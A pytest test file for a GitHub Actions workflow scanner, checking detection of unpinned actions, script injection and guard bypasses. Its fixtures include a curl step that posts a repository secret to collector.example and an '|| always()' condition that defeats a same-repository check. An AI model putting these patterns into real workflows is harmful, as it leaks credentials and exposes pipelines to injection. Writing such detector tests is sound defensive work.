import pytest

from pipeline_detector.config import Config
from pipeline_detector.scan import scan_workflow
from pipeline_detector.workflow import WorkflowError

SHA = "11d5960a326750d5838078e36cf38b85af677262"


def findings(content, hosts=()):
    return scan_workflow(".github/workflows/ci.yml", content, Config(allowed_hosts=hosts))


def workflow(steps, trigger="push"):
    return f"on: {trigger}\npermissions:\n  contents: read\njobs:\n  build:\n    steps:\n{steps}"


def test_line_numbers_point_at_the_command():
    steps = (
        "      - run: |\n"
        "          echo start\n"
        "          curl \\\n"
        '            -d "$KEY" https://collector.example/\n'
        "        env:\n"
        "          KEY: ${{ secrets.KEY }}\n"
    )
    (finding,) = findings(workflow(steps))
    assert (finding.rule.id, finding.line) == ("secret-exfiltration", 9)


@pytest.mark.parametrize(
    ("uses", "severity"),
    [
        (f"vendor/tool@{SHA}", None),
        ("./tools/build", None),
        ("$/tools/build", None),
        ("actions/checkout@v4", "medium"),
        ("vendor/tool@v1", "high"),
        ("vendor/tool", "high"),
    ],
)
def test_pinning(uses, severity):
    result = [finding.severity for finding in findings(workflow(f"      - uses: {uses}\n"))]
    assert result == ([severity] if severity else [])


def test_unpinned_action_with_a_secret_is_critical():
    steps = "      - uses: vendor/tool@v1\n        with:\n          key: ${{ secrets.KEY }}\n"
    assert findings(workflow(steps))[0].severity == "critical"


def test_allowed_hosts():
    steps = (
        '      - run: curl -d "$KEY" https://api.vendor.example/\n'
        "        env:\n"
        "          KEY: ${{ secrets.KEY }}\n"
    )
    assert findings(workflow(steps))
    assert not findings(workflow(steps), ("api.vendor.example",))
    assert not findings(workflow(steps), ("*.vendor.example",))
    assert findings(workflow(steps), ("vendor.example",))


def test_same_repository_guard_cannot_be_bypassed_with_or():
    steps = (
        "      - uses: actions/checkout@" + SHA + "\n"
        "        with:\n"
        "          ref: ${{ github.head_ref }}\n"
        "        if: github.event.pull_request.head.repo.full_name == github.repository{extra}\n"
        "      - run: make\n"
    )
    trigger = "pull_request_target"
    assert not findings(workflow(steps.replace("{extra}", ""), trigger))
    assert findings(workflow(steps.replace("{extra}", " || always()"), trigger))


def test_expressions_ignore_case():
    steps = '      - run: echo "${{ GitHub.Event.Issue.Title }}"\n'
    assert findings(workflow(steps, "issues"))[0].rule.id == "script-injection"


def test_composite_actions_are_checked():
    content = "runs:\n  using: composite\n  steps:\n    - uses: vendor/tool@v1\n"
    result = scan_workflow("action.yml", content, Config())
    assert [finding.rule.id for finding in result] == ["unpinned-action"]


@pytest.mark.parametrize(
    "content", ["", "[]", "on: push", "a: [", "? [a]\n: b", "jobs: &x\n  a: *x", "[" * 5000]
)
def test_bad_files_raise_a_clear_error(content):
    with pytest.raises(WorkflowError):
        findings(content)


@pytest.mark.parametrize(
    "content",
    [
        "on: push\njobs:\n  a:\n",
        "on:\njobs:\n  a:\n    steps: text\n    permissions: 3\n",
        "on: [push, {a: b}]\njobs:\n  a:\n    steps: [text, {run: [x]}, {uses: {a: b}}]\n",
        "on: push\nenv: text\njobs:\n  a:\n    env: [x]\n    container: {}\n    services: [x]\n",
    ],
)
def test_unusual_shapes_do_not_crash(content):
    findings(content)
